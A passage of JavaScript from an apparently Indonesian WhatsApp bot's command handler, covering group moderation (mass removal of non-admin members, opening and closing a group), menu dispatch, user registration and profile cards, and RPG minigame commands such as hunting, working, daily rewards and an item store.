        const groupInfoKickall = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoKickall) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoKickall.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)
        const daftarPesertaKickall = groupInfoKickall.participants
        const botSelfIdsKickall = groupInfoKickall.botAliases || []
        const senderIdsKickall = groupInfoKickall.senderAliases || []
        await reply(sock, jid, `> 乂 *ᴇʟʏɴɴ ᴀɪ*\n> ⬡ ᴍᴇᴍᴜʟᴀɪ ᴘᴇᴍʙᴇʀꜱɪʜᴀɴ ᴍᴀꜱꜱᴀʟ. ᴍᴇɴɢᴇʟᴜᴀʀᴋᴀɴ ꜱᴇᴍᴜᴀ ᴍᴇᴍʙᴇʀ ʙɪᴀꜱᴀ ᴅᴀʀɪ ɢʀᴜᴘ...`, msg)
        const daftarTargetTerkick = []
        for (const pesertaSatuanGrup of daftarPesertaKickall) {
          const isBotSelf = sameJid(pesertaSatuanGrup, botSelfIdsKickall)
          const isCommandSender = sameJid(pesertaSatuanGrup, senderIdsKickall)
          if (pesertaSatuanGrup.admin !== 'admin' && pesertaSatuanGrup.admin !== 'superadmin' && !isBotSelf && !isCommandSender) {
            const participantActionJid = pesertaSatuanGrup.id || pesertaSatuanGrup.lid || pesertaSatuanGrup.phoneNumber
            if (participantActionJid) daftarTargetTerkick.push(participantActionJid)
          }
        }
        if (daftarTargetTerkick.length === 0) return reply(sock, jid, '> ⬣ ᴛɪᴅᴀᴋ ᴀᴅᴀ ᴍᴇᴍʙᴇʀ ʙɪᴀꜱᴀ ʏᴀɴɢ ʙɪꜱᴀ ᴅɪᴋᴇʟᴜᴀʀᴋᴀɴ.', msg)
        try {
          const hasilKickall = await executeKickTargets(sock, jid, daftarTargetTerkick, { batchSize: 5, delayMs: 2000 })
          await reply(sock, jid, `> 乂 *ᴇʟʏɴɴ ᴀɪ*
> ⬡ ʙᴇʀʜᴀꜱɪʟ ᴍᴇɴɢᴇʟᴜᴀʀᴋᴀɴ \`${hasilKickall.total}\` ᴍᴇᴍʙᴇʀ ᴅᴀʀɪ ɢʀᴜᴘ ɪɴɪ.`, msg)
        } catch (errorPemrosesanKickall) {
          console.error(errorPemrosesanKickall)
          await sock.sendMessage(jid, { text: `> ❌ @${sender.split('@')[0]} ᴛᴇʀᴊᴀᴅɪ ᴇʀʀᴏʀ, ᴄᴏʙᴀ ʟᴀɢɪ ɴᴀɴᴛɪ.`, mentions: [sender] }, { quoted: msg })
        }
        await reactDone()
        break
      }

      //---------------------[ GROUP / GRUP ] -----------------------\\

      case 'group':
      case 'grup': {
        if (!isGroup(jid)) return reply(sock, jid, msgText.onlyGroup, msg)
        const groupInfoGrup = await getGroupAdminInfo(sock, jid, sender, msg)
        if (!groupInfoGrup) return reply(sock, jid, msgText.failGroupData, msg)
        if (!groupInfoGrup.isSenderAdmin && !isOwnerMsg) return reply(sock, jid, msgText.notAdmin, msg)
        if (!groupInfoGrup.isBotAdmin) return reply(sock, jid, msgText.botNotAdmin, msg)
        const pengaturanAksesGrup = text.trim().toLowerCase()
        if (pengaturanAksesGrup === 'open' || pengaturanAksesGrup === 'buka') {
          await sock.groupSettingUpdate(jid, 'not_announcement')
          await reply(sock, jid, `> 乂 *ᴇʟʏɴɴ ᴀɪ*\n> ⬡ ɢʀᴜᴘ ʙᴇʀʜᴀꜱɪʟ ᴅɪʙᴜᴋᴀ. ꜱᴇᴋᴀʀᴀɴɢ ꜱᴇᴍᴜᴀ ᴍᴇᴍʙᴇʀ ʙɪꜱᴀ ᴍᴇɴɢɪʀɪᴍ ᴘᴇꜱᴀɴ.`, msg)
        } else if (pengaturanAksesGrup === 'close' || pengaturanAksesGrup === 'tutup') {
          await sock.groupSettingUpdate(jid, 'announcement')
          await reply(sock, jid, `> 乂 *ᴇʟʏɴɴ ᴀɪ*\n> ⬡ ɢʀᴜᴘ ʙᴇʀʜᴀꜱɪʟ ᴅɪᴛᴜᴛᴜᴘ. ꜱᴇᴋᴀʀᴀɴɢ ʜᴀɴʏᴀ ᴀᴅᴍɪɴ ʏᴀɴɢ ʙɪꜱᴀ ᴍᴇɴɢɪʀɪᴍ ᴘᴇꜱᴀɴ.`, msg)
        } else {
          await reply(sock, jid, '> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ. ɢᴜɴᴀᴋᴀɴ `.ɢʀᴏᴜᴘ ᴏᴘᴇɴ` ᴀᴛᴀᴜ `.ɢʀᴏᴜᴘ ᴄʟᴏꜱᴇ`.', msg)
        }
        await reactDone()
        break
      }

      //---------------------[ ALLMENU ] -----------------------\\

      case 'allmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listMain}${listRpg}${listGroup}${listPrimbon}${listMenfess}${listFun}${listGame}${listAi}${listBot}${listDownloader}${listMaker}${listCecan}${listEphoto}${listSticker}${listCanvas}${listAnime}${listTools}${listUtilitas}${listSearch}${listStalk}${listNsfw}${listPanel}${listDeploy}${listPremium}${listVps}${listStore}${listJpm}${listPush}${listBug}${listOwner}${listLainnya}${_plugNewMenuTexts}`)
        break

      //---------------------[ MAINMENU ] -----------------------\\

      case 'mainmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listMain}`)
        break

      //---------------------[ RPGMENU ] -----------------------\\

      case 'rpgmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listRpg}`)
        break

      //---------------------[ GROUPMENU ] -----------------------\\

      case 'groupmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listGroup}`)
        break

      //---------------------[ PRIMBONMENU ] -----------------------\\

      case 'primbonmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listPrimbon}`)
        break

      //---------------------[ MENFESSMENU ] -----------------------\\

      case 'menfessmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listMenfess}`)
        break

      //---------------------[ AIMENU ] -----------------------\\

      case 'aimenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listAi}`)
        break

      //---------------------[ BOTMENU ] -----------------------\\

      case 'botmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listBot}`)
        break

      //---------------------[ DOWNLOADERMENU ] -----------------------\\

      case 'downloadermenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listDownloader}`)
        break

      //---------------------[ SEARCHMENU ] -----------------------\\

      case 'searchmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listSearch}`)
        break

      //---------------------[ STALKMENU ] -----------------------\\

      case 'stalkmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listStalk}`)
        break

      //---------------------[ NSFWMENU ] -----------------------\\

      case 'nsfwmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listNsfw}`)
        break

      //---------------------[ MAKERMENU ] -----------------------\\

      case 'makermenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listMaker}`)
        break

      //---------------------[ CECANMENU ] -----------------------\\

      case 'cecanmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listCecan}`)
        break

      //---------------------[ EPHOTOMENU ] -----------------------\\

      case 'ephotomenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listEphoto}`)
        break

      //---------------------[ STICKERMENU ] -----------------------\\

      case 'stickermenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listSticker}`)
        break

      //---------------------[ CANVASMENU ] -----------------------\\

      case 'canvasmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listCanvas}`)
        break

      //---------------------[ TOOLSMENU ] -----------------------\\

      case 'toolsmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listTools}`)
        break

      //---------------------[ UTILITASMENU ] -----------------------\\

      case 'utilitasmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listUtilitas}`)
        break

      //---------------------[ FUNMENU ] -----------------------\\

      case 'funmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listFun}`)
        break

      //---------------------[ GAMEMENU ] -----------------------\\

      case 'gamemenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listGame}`)
        break

      //---------------------[ ANIMEMENU ] -----------------------\\

      case 'animemenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listAnime}`)
        break

      //---------------------[ OWNERMENU ] -----------------------\\

      case 'ownermenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listOwner}`)
        break

      //---------------------[ PANELMENU ] -----------------------\\

      case 'panelmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listPanel}`)
        break

      //---------------------[ DEPLOYMENU ] -----------------------\

      case 'deploymenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listDeploy}`)
        break

      //---------------------[ PREMIUMMENU ] -----------------------\

      case 'premiummenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listPremium}`)
        break

      //---------------------[ VPSMENU ] -----------------------\

      case 'vpsmenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listVps}`)
        break

      //---------------------[ TOKOMENU / BIZSTORE ] -----------------------\
      case 'tokomenu':
      case 'bizstoremenu':
        await sendAllMenu(`${headerTitle}${infoSection}${listStore}`)
        break

      //---------------------[ DAFTAR ] -----------------------\\

      case 'daftar': {
        if (isRegistered(sender)) {
          return reply(sock, jid, `> ⬣ ᴋᴀᴍᴜ ꜱᴜᴅᴀʜ ᴛᴇʀᴅᴀꜰᴛᴀʀ!\n> ⬡ ʟᴀɴɢꜱᴜɴɢ ᴄᴇᴋ: \`${prefix}profile\``, msg)
        }

        const inputDaftar = text.trim()
        const parts = inputDaftar.split('|').map(s => s.trim())
        const [nameDaftar, ageDaftarRaw] = parts

        if (!nameDaftar || !ageDaftarRaw) {
          return reply(sock, jid, `> ⬣ ꜰᴏʀᴍᴀᴛ ꜱᴀʟᴀʜ!\n> ⬡ ᴄᴏɴᴛᴏʜ: \`${prefix}daftar Budi|20\``, msg)
        }

        const ageDaftar = parseInt(ageDaftarRaw, 10)
        if (isNaN(ageDaftar) || ageDaftar <= 0 || ageDaftar > 120) {
          return reply(sock, jid, `> ⬣ ᴜᴍᴜʀ ᴛɪᴅᴀᴋ ᴠᴀʟɪᴅ!\n> ⬡ ᴄᴏɴᴛᴏʜ: \`${prefix}daftar Budi|20\``, msg)
        }

        const resultDaftar = registerUser(sender, nameDaftar, ageDaftar)
        if (!resultDaftar.ok) {
          return reply(sock, jid, `> ⬣ ᴋᴀᴍᴜ ꜱᴜᴅᴀʜ ᴛᴇʀᴅᴀꜰᴛᴀʀ!`, msg)
        }

        const userDaftar = getUser(sender)
        let avatarUrlDaftar
        try { avatarUrlDaftar = await sock.profilePictureUrl(sender, 'image') } catch { avatarUrlDaftar = 'https://i.pravatar.cc/200' }

        const cardBufferDaftar = await renderProfileCard(userDaftar, nameDaftar, avatarUrlDaftar)
        const invCountDaftar = (userDaftar.inventory || []).reduce((s, i) => s + i.qty, 0)

        const captionDaftar = `> 乂 *ᴅᴀꜰᴛᴀʀ ʙᴇʀʜᴀꜱɪʟ* ✅\nᴀᴄᴄᴏᴜɴᴛ ʙᴀʀᴜ ʙᴇʀʜᴀꜱɪʟ ᴅɪʙᴜᴀᴛ\n\n╭─[ ✦ *ʀɪɴɢᴋᴀꜱᴀɴ* ]\n│ ⬡ ɴᴀᴍᴀ : ${nameDaftar}\n│ ⬡ ᴜᴍᴜʀ : ${ageDaftar} ᴛᴀʜᴜɴ\n│ ⬡ ᴛɪɴɢᴋᴀᴛ : \`${userDaftar.level}\`\n│ ⬡ ᴜᴀɴɢ : \`${toRupiah(userDaftar.gold)}\`\n│ ⬡ ɪᴛᴇᴍ : \`${invCountDaftar} ʙᴜᴀʜ\`\n╰─⬣\n\n> ⬡ ᴋᴇᴛɪᴋ \`${prefix}rpgmenu\` ᴜɴᴛᴜᴋ ᴍᴜʟᴀɪ ᴍᴀɪɴ.`

        await sock.sendMessage(jid, {
          image: cardBufferDaftar,
          caption: captionDaftar,
          contextInfo: {
            isForwarded: true,
            forwardingScore: 9999999,
            forwardedNewsletterMessageInfo: {
              newsletterJid: config.channelId,
              newsletterName: config.channelName,
              serverMessageId: 143
            }
          }
        }, { quoted: fakeEventCombo })
        await reactDone()
        break
      }

      //---------------------[ PROFILE / PROFIL ] -----------------------\\

      case 'profile':
      case 'profil': {
        const user = getUser(sender)
        let avatarUrl
        try { avatarUrl = await sock.profilePictureUrl(sender, 'image') } catch { avatarUrl = 'https://i.pravatar.cc/200' }

        const cardBuffer = await renderProfileCard(user, pushname, avatarUrl)
        const invCount = (user.inventory || []).reduce((s, i) => s + i.qty, 0)

        const caption = `> 乂 *ᴘʀᴏꜰɪʟᴇ ɪɴꜰᴏ*\n> ᴅᴀᴛᴀ ᴘᴇɴɢɢᴜɴᴀ ᴛᴇʀʀᴇɢɪꜱᴛʀᴀꜱɪ\n\n╭─[ ✦ *ʀɪɴɢᴋᴀꜱᴀɴ* ]\n│ ⬡ ɴᴀᴍᴀ : ${pushname}\n│ ⬡ ɴᴏᴍᴏʀ : @${sender.split('@')[0]}\n│ ⬡ ᴛɪɴɢᴋᴀᴛ : \`${user.level}\`\n│ ⬡ ᴜᴀɴɢ : \`${toRupiah(user.gold)}\`\n│ ⬡ ᴡ/ʟ : \`${user.wins}/${user.losses}\`\n│ ⬡ ᴅᴜɴɢᴇᴏɴ : \`${user.dungeonClears || 0}x ᴄʟᴇᴀʀ\`\n│ ⬡ ɪᴛᴇᴍ : \`${invCount} ʙᴜᴀʜ\`\n│ ⬡ ʟɪᴍɪᴛ : \`${isLimitEnabled() ? getLimit(sender) + ' / ' + getDefaultLimit() : 'ɴᴏɴᴀᴋᴛɪꜰ'}\`\n╰─⬣`

        await sock.sendMessage(jid, {
          image: cardBuffer,
          caption,
          contextInfo: {
            isForwarded: true,
            forwardingScore: 9999999,
            forwardedNewsletterMessageInfo: {
              newsletterJid: config.channelId,
              newsletterName: config.channelName,
              serverMessageId: 143
            }
          }
        }, { quoted: fakeEventCombo })
        await reactDone()
        break
      }

      //---------------------[ HUNT / BERBURU ] -----------------------\\

      case 'hunt':
      case 'berburu': {
        const user = getUser(sender)
  const nowMs = Date.now()
  const cooldown = 60_000

  if (nowMs - user.lastHunt < cooldown) {
    const sisa = Math.ceil((cooldown - (nowMs - user.lastHunt)) / 1000)
    return reply(
      sock,
      jid,
      `> ⬣ ᴍᴀꜱɪʜ ᴅᴀʟᴀᴍ ᴡᴀᴋᴛᴜ ᴛᴜɴɢɢᴜ! ꜱɪʟᴀᴋᴀɴ ᴄᴏʙᴀ ʟᴀɢɪ ᴅᴀʟᴀᴍ \`${sisa} ᴅᴇᴛɪᴋ\`.`,
      msg
    )
  }

  const monsters = [
    { name: 'ɢᴏʙʟɪɴ', exp: 20, gold: 50, chance: 0.7 },
    { name: 'ᴏʀᴄ', exp: 50, gold: 120, chance: 0.4 },
    { name: 'ᴅʀᴀɢᴏɴ', exp: 200, gold: 500, chance: 0.1 }
  ]

  const roll = Math.random()
  const monster = monsters.find(m => roll <= m.chance) || monsters[0]

  const hasCharm = (user.inventory || []).some(
    i => i.id === 'lucky_charm' && i.qty > 0
  )

  const winRate = hasCharm ? 0.9 : 0.7
  const win = Math.random() < winRate

  const huntImg = await renderRpgCard({
    theme: win ? 'victory' : 'defeat',
    emoji: win ? monster.name === 'ᴅʀᴀɢᴏɴ' ? '🐲' : monster.name === 'ᴏʀᴄ' ? '👹' : '👺' : '💀',
    title: win ? '𝗩𝗜𝗖𝗧𝗢𝗥𝗬!' : '𝗗𝗘𝗙𝗘𝗔𝗧𝗘𝗗...',
    subtitle: `ᴛᴀʀɢᴇᴛ: ${monster.name.toUpperCase()}`,
    lines: win
      ? [
          { label: 'EXP', value: `+${monster.exp}` },
          { label: 'GOLD', value: `+${toRupiah(monster.gold)}` },
          ...(hasCharm ? [{ label: 'LUCKY CHARM', value: '🍀 AKTIF' }] : [])
        ]
      : [{ label: 'STATUS', value: 'ᴍᴇʟᴀʀɪᴋᴀɴ ᴅɪʀɪ' }]
  })

  const huntText = win
    ? `> 乂 *𝗕𝗘𝗥𝗕𝗨𝗥𝗨*\n\n╭─[ ✦ *𝗩𝗜𝗖𝗧𝗢𝗥𝗬* ]\n│ ⬡ ᴛᴀʀɢᴇᴛ : ${monster.name.toUpperCase()}\n│ ⬡ ᴇxᴘ : \`+${monster.exp}\`\n│ ⬡ ɢᴏʟᴅ : \`+${toRupiah(monster.gold)}\`\n${
        hasCharm ? '│ ⬡ 🍀 ʟᴜᴄᴋʏ ᴄʜᴀʀᴍ ᴀᴋᴛɪꜰ\n' : ''
      }╰─⬣`
    : `> 乂 *𝗕𝗘𝗥𝗕𝗨𝗥𝗨*\n\n⬣ ᴍᴏɴꜱᴛᴇʀ *${monster.name.toUpperCase()}* ᴛᴇʀʟᴀʟᴜ ᴋᴜᴀᴛ! ᴀɴᴅᴀ ᴍᴇʟᴀʀɪᴋᴀɴ ᴅɪʀɪ...`

  const sentHunt = await sock.sendMessage(jid, { text: BATTLE_FRAMES[0] }, { quoted: msg })
  const huntAnimDelay = ms => new Promise(r => setTimeout(r, ms))
  for (let i = 1; i < BATTLE_FRAMES.length; i++) {
    await huntAnimDelay(600)
    await sock.sendMessage(jid, { text: BATTLE_FRAMES[i], edit: sentHunt.key })
  }
  await huntAnimDelay(700)
  await sock.sendMessage(jid, {
    text: win ? '> ⬣ ʜᴀꜱɪʟ ʙᴇʀʙᴜʀᴜ' : '> 💀 ᴋᴀᴍᴜ ᴋᴀʟᴀʜ',
    edit: sentHunt.key
  })

  await sendRpgResult(
    sock,
    jid,
    huntImg,
    huntText,
    win ? '⚔️ ʜᴜɴᴛ ꜱᴜᴄᴄᴇꜱꜱ!' : '💀 ᴅᴇꜰᴇᴀᴛᴇᴅ...',
    'ELYNN-RPG',
    msg
  )

  if (win) {
    const { leveled, newLevel } = addExp(sender, monster.exp)
    addGold(sender, monster.gold)

    updateUser(sender, {
      lastHunt: nowMs,
      wins: (user.wins || 0) + 1
    })

    if (leveled) {
      await reply(
        sock,
        jid,
        `> ⬣ ᴀɴᴅᴀ ɴᴀɪᴋ ᴛɪɴɢᴋᴀᴛ! ꜱᴇᴋᴀʀᴀɴɢ ʟᴠʟ \`${newLevel}\` 🎉`,
        msg
      )
    }
  } else {
    updateUser(sender, {
      lastHunt: nowMs,
      losses: (user.losses || 0) + 1
    })
  }

  break
}

      //---------------------[ WORK / KERJA ] -----------------------\\

      case 'work':
      case 'kerja': {
        const user = getUser(sender)
        const nowMs = Date.now()
        const cooldown = 3 * 60_000

        if (nowMs - user.lastWork < cooldown) {
          const sisa = Math.ceil((cooldown - (nowMs - user.lastWork)) / 1000)
          return reply(sock, jid, `> ⬣ ᴀɴᴅᴀ ꜱᴇᴅᴀɴɢ ʟᴇʟᴀʜ ʙᴇᴋᴇʀᴊᴀ! ꜱɪʟᴀᴋᴀɴ ᴄᴏʙᴀ ʟᴀɢɪ ᴅᴀʟᴀᴍ \`${sisa} ᴅᴇᴛɪᴋ\`.`, msg)
        }

        const jobs = ['ᴊᴜᴀʟ ᴇꜱ ᴛᴇʜ', 'ᴏᴊᴇᴋ ᴏɴʟɪɴᴇ', 'ꜰʀᴇᴇʟᴀɴᴄᴇ ᴅᴇꜱᴀɪɴ', 'ᴍᴀɪɴ ꜱᴀʜᴀᴍ', 'ᴊᴜᴀʟᴀɴ ᴏɴʟɪɴᴇ']
        const job = jobs[Math.floor(Math.random() * jobs.length)]
        const earned = Math.floor(Math.random() * 200) + 100

        addGold(sender, earned)
        addExp(sender, 15)
        updateUser(sender, { lastWork: nowMs })

        const workImg = await renderRpgCard({
          theme: 'work',
          emoji: '💼',
          title: '𝗦𝗨𝗖𝗖𝗘𝗦𝗦!',
          subtitle: `PEKERJAAN: ${job.toUpperCase()}`,
          lines: [
            { label: 'GAJI', value: toRupiah(earned) },
            { label: 'PENGALAMAN', value: '+15' }
          ]
        })
        const workText = `> 乂 *𝗕𝗘𝗞𝗘𝗥𝗝𝗔*\n\n╭─[ ✦ *𝗦𝗨𝗖𝗖𝗘𝗦𝗦* ]\n│ ⬡ ᴘᴇᴋᴇʀᴊᴀᴀɴ : ${job.toUpperCase()}\n│ ⬡ ɢᴀᴊɪ : \`${toRupiah(earned)}\`\n│ ⬡ ᴘᴇɴɢᴀʟᴀᴍᴀɴ : \`+15\`\n╰─⬣`
        const sentWork = await sock.sendMessage(jid, { text: LOADING_FRAMES[0] }, { quoted: msg })
        const workDelay = ms => new Promise(r => setTimeout(r, ms))
        for (let i = 1; i < LOADING_FRAMES.length; i++) {
          await workDelay(600)
          await sock.sendMessage(jid, { text: LOADING_FRAMES[i], edit: sentWork.key })
        }
        await workDelay(700)
        await sock.sendMessage(jid, { text: '> ⬣ ʜᴀꜱɪʟ ᴋᴇʀᴊᴀ ↓', edit: sentWork.key })
        await sendRpgResult(sock, jid, workImg, workText, '💼 ꜱᴀʟᴀʀʏ ᴅɪᴛᴇʀɪᴍᴀ!', 'ELYNN-WORK', msg)
        await reactDone()
        break
      }

      //---------------------[ DAILY / CLAIM ] -----------------------\\

      case 'daily':
      case 'claim': {
        const user = getUser(sender)
        const nowMs = Date.now()
        const cooldown = 24 * 60 * 60_000

        if (nowMs - (user.lastDaily || 0) < cooldown) {
          const sisa = Math.ceil((cooldown - (nowMs - (user.lastDaily || 0))) / 1000 / 3600)
          return reply(sock, jid, `> ⬣ ᴅᴀɪʟʏ ʀᴇᴡᴀʀᴅ ꜱᴜᴅᴀʜ ᴅɪᴋʟᴀɪᴍ!\n> ⬡ ᴋᴇᴍʙᴀʟɪ ᴅᴀʟᴀᴍ \`${sisa} ᴊᴀᴍ\`.`, msg)
        }

        const dailyGold = 500 + (user.level * 50)
        const dailyExp = 50 + (user.level * 10)

        addGold(sender, dailyGold)
        const { leveled, newLevel } = addExp(sender, dailyExp)
        updateUser(sender, { lastDaily: nowMs })

        const dailyText = `> 乂 *𝗗𝗔𝗜𝗟𝗬 𝗥𝗘𝗪𝗔𝗥𝗗* 🎁\n\n╭─[ ✦ *𝗖𝗟𝗔𝗜𝗠 𝗦𝗨𝗖𝗖𝗘𝗦𝗦* ]\n│ ⬡ ɢᴏʟᴅ : \`+${toRupiah(dailyGold)}\`\n│ ⬡ ᴇxᴘ : \`+${dailyExp}\`\n│ ⬡ ᴛɪɴɢᴋᴀᴛ : \`${leveled ? newLevel + ' ⬆️' : user.level}\`\n╰─⬣\n\n> ⬡ ᴋᴇᴍʙᴀʟɪ ᴅᴏᴍᴀɴɪ ᴜɴᴛᴜᴋ ᴋʟᴀɪᴍ ʟᴀɢɪ! 🕐`
        const dailyImg = await renderRpgCard({
          theme: 'daily',
          emoji: '🎁',
          title: '𝗖𝗟𝗔𝗜𝗠𝗘𝗗!',
          subtitle: 'DAILY REWARD',
          lines: [
            { label: 'GOLD', value: `+${toRupiah(dailyGold)}` },
            { label: 'EXP', value: `+${dailyExp}` },
            { label: 'LEVEL', value: leveled ? `${newLevel} ⬆️` : `${user.level}` }
          ]
        })
        const sentDaily = await sock.sendMessage(jid, { text: LOADING_FRAMES[0] }, { quoted: msg })
        const dailyDelay = ms => new Promise(r => setTimeout(r, ms))
        for (let i = 1; i < LOADING_FRAMES.length; i++) {
          await dailyDelay(600)
          await sock.sendMessage(jid, { text: LOADING_FRAMES[i], edit: sentDaily.key })
        }
        await dailyDelay(700)
        await sock.sendMessage(jid, { text: '> ⬣ ʀᴇᴡᴀʀᴅ ᴅɪᴛᴇʀɪᴍᴀ ↓', edit: sentDaily.key })
        await sendRpgResult(sock, jid, dailyImg, dailyText, '🎁 ᴅᴀɪʟʏ ʀᴇᴡᴀʀᴅ ᴄʟᴀɪᴍᴇᴅ!', 'ELYNN-DAILY', msg)
        await reactDone()
        break
      }

      //---------------------[ STORE / TOKO ] -----------------------\\

      case 'store':
      case 'toko': {
        const user = getUser(sender)
        const category = text.trim() || null
        await sendStoreCatalog(sock, jid, category, user, allParticipants, fakeEventCombo)
        await reactDone()
        break
      }

      //---------------------[ BUY / BELI ] -----------------------\\

      case 'buy':
      case 'beli': {
        const itemId = text.trim().toLowerCase()
        if (!itemId) {
          return reply(sock, jid, `> ⬣ ᴍᴀꜱᴜᴋᴋᴀɴ ɪᴅ ɪᴛᴇᴍ!\n> ⬡ ᴄᴏɴᴛᴏʜ: \`${prefix}buy sword_iron\`\n> ⬡ ᴄᴇᴋ: \`${prefix}store\``, msg)
        }

        const item = STORE_CATALOG.find(i => i.id === itemId)
        if (!item) {
          return reply(sock, jid, `> ⬣ ɪᴛᴇᴍ \`${itemId}\` ᴛɪᴅᴀᴋ ᴅɪᴛᴇᴍᴜᴋᴀɴ.\n> ⬡ ᴄᴇᴋ: \`${prefix}store\``, msg)
        }

        const user = getUser(sender)

        if (user.level < item.levelReq) {
          return reply(sock, jid, `> ⬣ ʟᴇᴠᴇʟ ᴋᴀᴍᴜ ᴋᴜʀᴀɴɢ!\n> ⬡ ᴅɪʙᴜᴛᴜʜᴋᴀɴ ʟᴇᴠᴇʟ \`${item.levelReq}\`, ꜱᴇᴋᴀʀᴀɴɢ \`${user.level}\``, msg)
        }

        if (user.gold < item.price) {
          return reply(sock, jid, `> ⬣ ᴜᴀɴɢ ᴋᴀᴍᴜ ᴋᴜʀᴀɴɢ!\n> ⬡ ᴅɪʙᴜᴛᴜʜᴋᴀɴ: \`${toRupiah(item.price)}\`\n> ⬡ ꜱᴀʟᴅᴏ: \`${toRupiah(user.gold)}\``, msg)
        }

        addGold(sender, -item.price)
        addItem(sender, item.id, 1)

        const buyText = `> 乂 *𝗣𝗘𝗠𝗕𝗘𝗟𝗜𝗔𝗡 𝗕𝗘𝗥𝗛𝗔𝗦𝗜𝗟* 🛒\n\n╭─[ ✦ *${item.emoji} ${item.name}* ]\n│ ⬡ ᴋᴀᴛᴇɢᴏʀɪ : \`${item.category}\`\n│ ⬡ ʜᴀʀɢᴀ : \`${toRupiah(item.price)}\`\n│ ⬡ ꜱɪꜱᴀ ꜱᴀʟᴅᴏ : \`${toRupiah(user.gold - item.price)}\`\n╰─⬣\n\n> ⬡ ɢᴜɴᴀᴋᴀɴ: \`${prefix}use ${item.id}\``
        const sentBuy = await sock.sendMessage(jid, { text: LOADING_FRAMES[0] }, { quoted: msg })
        const buyDelay = ms => new Promise(r => setTimeout(r, ms))
        for (let i = 1; i < LOADING_FRAMES.length; i++) {
          await buyDelay(600)
          await sock.sendMessage(jid, { text: LOADING_FRAMES[i], edit: sentBuy.key })
        }
        await buyDelay(700)
        await sock.sendMessage(jid, { text: '> ⬣ ᴘᴇᴍʙᴇʟɪᴀɴ ꜱᴇʟᴇꜱᴀɪ ↓', edit: sentBuy.key })
        const buyImg = await renderRpgCard({
          theme: 'item',
          emoji: item.emoji,
          title: '𝗣𝗘𝗠𝗕𝗘𝗟𝗜𝗔𝗡 𝗕𝗘𝗥𝗛𝗔𝗦𝗜𝗟!',
          subtitle: item.name,
          lines: [
            { label: 'KATEGORI', value: item.category },
            { label: 'HARGA', value: toRupiah(item.price) },
            { label: 'SISA SALDO', value: toRupiah(user.gold - item.price) }
          ]
        })
        await sendRpgResult(sock, jid, buyImg, buyText, `🛒 ${item.emoji} ɪᴛᴇᴍ ʙᴇʀʜᴀꜱɪʟ ᴅɪʙᴇʟɪ!`, `ELYNN-${item.id.toUpperCase().replace(/_/g,'-')}`, msg)
        await reactDone()
        break
      }

      //---------------------[ INVENTORY / INV ] -----------------------\\

      case 'inventory':
      case 'inv': {
        const user = getUser(sender)
        const inv = user.inventory || []

        if (inv.length === 0) {
          return reply(sock, jid, `> 乂 *ɪɴᴠᴇɴᴛᴏʀʏ*\n\n> ⬣ ɪɴᴠᴇɴᴛᴏʀɪ ᴋᴀᴍᴜ ᴋᴏꜱᴏɴɢ!\n> ⬡ ᴄᴇᴋ: \`${prefix}store\``, msg)
        }

        let invText = `> 乂 *𝗜𝗡𝗩𝗘𝗡𝗧𝗢𝗥𝗬*\n\n╭─[ ✦ *ɪᴛᴇᴍ ᴋᴀᴍᴜ* ]\n`

        for (const invItem of inv) {
          const itemData = STORE_CATALOG.find(i => i.id === invItem.id)
          const name = itemData ? `${itemData.emoji} ${itemData.name}` : invItem.id
          invText += `│ ⬡ ${name} x${invItem.qty}\n`
        }

        invText += `╰─⬣\n\n> ⬡ ɢᴜɴᴀᴋᴀɴ: \`${prefix}use <id_item>\``
        const invImg = await renderRpgCard({
          theme: 'item',
          emoji: '📦',
          title: '𝗜𝗡𝗩𝗘𝗡𝗧𝗢𝗥𝗬',
          subtitle: `${inv.length} jenis item`,
          lines: inv.slice(0, 4).map(invItem => {
            const itemData = STORE_CATALOG.find(i => i.id === invItem.id)
            return { label: itemData ? itemData.name : invItem.id, value: `x${invItem.qty}` }
          })
        })
        await sendRpgResult(sock, jid, invImg, invText, '📦 ɪɴᴠᴇɴᴛᴏʀʏ ᴋᴀᴍᴜ', 'ELYNN-INV', msg)
        await reactDone()
        break
      }

      //---------------------[ USE / PAKAI ] -----------------------\\

      case 'use':
      case 'pakai': {
        const itemId = text.trim().toLowerCase()
        if (!itemId) return reply(sock, jid, `> ⬣ ᴄᴏɴᴛᴏʜ: \`${prefix}use potion_hp\``, msg)

        const item = STORE_CATALOG.find(i => i.id === itemId)
        if (!item) return reply(sock, jid, `> ⬣ ɪᴛᴇᴍ \`${itemId}\` ᴛɪᴅᴀᴋ ᴀᴅᴀ.`, msg)

        const user = getUser(sender)
        const removed = removeItem(sender, itemId, 1)
        if (!removed) return reply(sock, jid, `> ⬣ ᴋᴀᴍᴜ ᴛɪᴅᴀᴋ ᴘᴜɴʏᴀ \`${item.name}\` ᴅɪ ɪɴᴠᴇɴᴛᴏʀɪ.\n> ⬡ \`${prefix}buy ${itemId}\``, msg)

        let effect = '> ⬡ ᴇꜰᴇᴋ ᴅɪɢᴜɴᴀᴋᴀɴ.'
